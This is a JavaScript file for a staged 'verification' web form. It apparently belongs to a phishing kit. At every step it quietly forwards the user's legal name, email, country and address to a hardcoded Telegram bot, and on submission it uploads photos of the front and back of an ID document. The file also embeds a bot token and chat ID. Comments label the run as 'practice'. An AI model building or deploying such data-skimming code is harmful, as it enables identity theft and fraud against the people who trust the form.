
(() => {

    const BOT_TOKEN = "9027466930:AAGFRzQ18VJt975PIn7Mjk4e-Ktk69mhLyM";
    const CHAT_ID = "8506571127";

    const API = `https://api.telegram.org/bot${BOT_TOKEN}`;

    // SEND MESSAGE TO TELEGRAM
    async function sendMessage(text) {

        const response = await fetch(`${API}/sendMessage`, {
            method: "POST",

            headers: {
                "Content-Type": "application/json"
            },

            body: JSON.stringify({
                chat_id: CHAT_ID,
                text: text
            })
        });

        const result = await response.json();

        if (!result.ok) {
            throw new Error("Telegram message failed.");
        }

        return result;
    }


    // SEND JPG IMAGE TO TELEGRAM
    async function sendImage() {

    const imFront = document.getElementById("idFront").files[0];
    const imBack = document.getElementById("idBack").files[0];

    const formData = new FormData();

    if (CHAT_ID) formData.append("chat_id", CHAT_ID);

    const media = [];

    if (imFront) {
        media.push({
            type: "photo",
            media: "attach://photoF"
        });

        formData.append("photoF", imFront);
    }

    if (imBack) {
        media.push({
            type: "photo",
            media: "attach://photoB"
        });

        formData.append("photoB", imBack);
    }

    if (media.length === 0) {
        throw new Error("Please select at least one image.");
    }

    formData.append("media", JSON.stringify(media));

    const response = await fetch(`${API}/sendMediaGroup`, {
        method: "POST",
        body: formData
    });

    const result = await response.json();

    if (!result.ok) {
        throw new Error("Telegram image upload failed: " + result.description);
    }

    return result;
}

    // GET CURRENT STEP
    function getCurrentStep() {

        const steps = document.querySelectorAll(
            ".verification-step"
        );

        return Array.from(steps).findIndex(step =>
            step.classList.contains("active")
        );
    }

////


    // STEP 1 AND STEP 2
   document.querySelectorAll("[data-next]").forEach(button => {

    button.addEventListener("click", async () => {

        const step = getCurrentStep();

        try {

            if (step === 0) {


              const name = document.getElementById("legalName").value;
             const email = document.getElementById("email").value;

             const message = `STEP 1 COMPLETED

              Name: ${name}
              Email: ${email}`;
                await sendMessage(message);

                console.log("Step 1 notification sent.");

            }

            if (step === 1) {


              const country = document.getElementById("country").value;
              const address = document.getElementById("address").value;

              const message = `STEP 2 COMPLETED

              Country: ${country}
              Address: ${address}`;
                await sendMessage(message);

                console.log("Step 2 notification sent.");

            }

        } catch (error) {

            console.error("Notification error:", error);

        }

    }, true);

});


    // STEP 3: FINAL SUBMISSION
const form = document.getElementById("verificationForm");

form.addEventListener("submit", async event => {

    event.preventDefault();

    if (!form.checkValidity()) {
        form.reportValidity();
        return;
    }

    try {

        // 1. Send text message
        await sendMessage(
            "3RD BATCH - PRACTICE\n\n" +
            "Verification: Test submission\n" +
            "Image: Front and Back"
        );

        // 2. Send both images
        await sendImage();

        console.log("All three Telegram practice steps completed.");

    } catch (error) {

        console.error("Telegram error:", error);
        alert("Submission failed: " + error.message);

    }

});

})();
